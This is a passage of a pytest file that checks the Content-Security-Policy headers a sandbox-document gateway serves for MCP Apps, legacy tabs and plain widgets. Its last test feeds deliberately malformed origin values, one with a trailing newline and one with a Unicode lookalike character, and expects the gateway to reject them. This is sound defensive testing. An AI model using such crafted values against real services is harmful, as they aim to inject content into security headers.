    assert policy.size() == 33 * len(long_source)
    body = open(sd.__file__ or "", encoding="utf-8").read()
    assert (
        "len(html) + (p.size() if p else 0)" in body
    ), "the stash's byte bound no longer counts a retained MCP App policy"


async def _served_app_policy(mcp_app: dict) -> str:
    resp = await sd.api_stash_sandbox_doc(_mint_req({"html": "<p>app</p>", "mcp_app": mcp_app}))
    assert resp.status == 200, resp.body
    doc_id, token = _split(json.loads(resp.body)["url"])
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    return served.headers["Content-Security-Policy"]


def _directive(policy: str, name: str) -> str:
    found = [d.strip() for d in policy.split(";") if d.strip().split(" ")[0] == name]
    assert len(found) == 1, (name, policy)
    return found[0]


@pytest.mark.asyncio
async def test_an_mcp_app_reaches_the_origins_it_declares_and_nothing_else() -> None:
    # The app's policy is the whole header: no dashboard policy rides along to
    # cap a declared origin, and an origin it did not declare is in no directive.
    csp = await _served_app_policy(
        {
            "connect": ["https://api.example.com", "wss://stream.example.com"],
            "resource": ["https://*.cloudfront.net"],
            "frame": ["https://player.example.com"],
            "base_uri": ["https://cdn.example.com"],
        }
    )
    assert ", " not in csp, "a second policy came back; the stricter one would cap the app"
    assert _directive(csp, "default-src") == "default-src 'none'"
    assert _directive(csp, "connect-src") == (
        "connect-src https://api.example.com wss://stream.example.com"
    )
    for name, defaults in (
        ("script-src", "'self' 'unsafe-inline'"),
        ("style-src", "'self' 'unsafe-inline'"),
        ("img-src", "'self' data:"),
        ("font-src", "'self' data:"),
        ("media-src", "'self' data:"),
    ):
        assert _directive(csp, name) == f"{name} {defaults} https://*.cloudfront.net"
    assert _directive(csp, "frame-src") == "frame-src https://player.example.com"
    assert _directive(csp, "base-uri") == "base-uri 'self' https://cdn.example.com"
    # Nothing of the dashboard's own policy: its CDNs, esm.sh, loopback sockets.
    for undeclared in ("esm.sh", "jsdelivr", "tailwindcss", "ws://localhost", "wasm-unsafe-eval"):
        assert undeclared not in csp


@pytest.mark.asyncio
async def test_an_mcp_app_that_declares_nothing_gets_the_spec_default() -> None:
    # SEP-1865's restrictive default, with the frame's own grants around it.
    csp = await _served_app_policy({"connect": [], "resource": [], "frame": [], "base_uri": []})
    assert csp.startswith("sandbox allow-scripts allow-forms; default-src 'none'; ")
    assert _directive(csp, "script-src") == "script-src 'self' 'unsafe-inline'"
    assert _directive(csp, "img-src") == "img-src 'self' data:"
    assert _directive(csp, "connect-src") == "connect-src 'none'"
    assert _directive(csp, "frame-src") == "frame-src 'none'"
    assert _directive(csp, "object-src") == "object-src 'none'"
    assert _directive(csp, "base-uri") == "base-uri 'self'"
    assert _directive(csp, "form-action") == "form-action 'none'"
    assert _directive(csp, "worker-src") == "worker-src 'self' blob:"
    assert "allow-same-origin" not in csp and "allow-top-navigation" not in csp
    assert "frame-ancestors 'self'" in csp


@pytest.mark.asyncio
async def test_a_tab_from_before_this_release_gets_the_header_it_got_before() -> None:
    # An older tab posts only connect and base_uri, and its document's own <meta>
    # policy names resources the gateway never checked. Its header is the one it
    # got before this release, the dashboard's policy included as the ceiling.
    csp = await _served_app_policy(
        {"connect": ["https://api.example.com"], "base_uri": ["https://cdn.example.com"]}
    )
    first, second = csp.split(", default-src", 1)
    assert first.startswith(
        "sandbox allow-scripts allow-forms; connect-src https://api.example.com; "
        "object-src 'none'; base-uri 'self' https://cdn.example.com; form-action 'none'; "
        "frame-ancestors "
    )
    assert second.startswith(" 'self'; script-src 'self'") and "frame-ancestors" not in second


@pytest.mark.asyncio
async def test_a_tab_from_before_this_release_drops_an_entry_now_refused() -> None:
    # Its client accepted entries the new rule refuses (a local address); they
    # are dropped, not granted, and the rest of its app still opens.
    csp = await _served_app_policy(
        {"connect": ["https://api.example.com", "https://localhost"], "base_uri": []}
    )
    assert "connect-src https://api.example.com;" in csp and "localhost;" not in csp.split(",")[0]


@pytest.mark.asyncio
async def test_a_tab_from_before_this_release_is_not_held_to_the_new_budget() -> None:
    # Its two lists were never budgeted, and each appears once in its header.
    long_list = [f"https://h{i:02d}-" + "a" * 60 + ".example" for i in range(20)]
    csp = await _served_app_policy({"connect": long_list, "base_uri": []})
    assert "connect-src " + " ".join(long_list) + ";" in csp


@pytest.mark.asyncio
async def test_a_plain_document_keeps_its_policy_exactly() -> None:
    # Only an MCP App's document changed: a widget, preview or artifact still
    # gets the generic header and nothing of an app's.
    doc_id, token = await _mint("<p>widget</p>")
    served = await sd.serve_sandbox_doc(_serve_req(doc_id, token))
    assert served.headers["Content-Security-Policy"] == (
        "sandbox allow-scripts; connect-src 'none'; object-src 'none'; "
        "base-uri 'none'; form-action 'none'; frame-ancestors 'self'"
    )


@pytest.mark.asyncio
@pytest.mark.parametrize("bad", ["https://a.example\n", "https://\u017f.example"])
async def test_an_mcp_app_source_must_match_the_grammar_in_full(bad: str) -> None:
    resp = await sd.api_stash_sandbox_doc(
        _mint_req({"html": "<p>app</p>", "mcp_app": {"connect": [bad], "resource": []}})
    )
    assert resp.status == 400
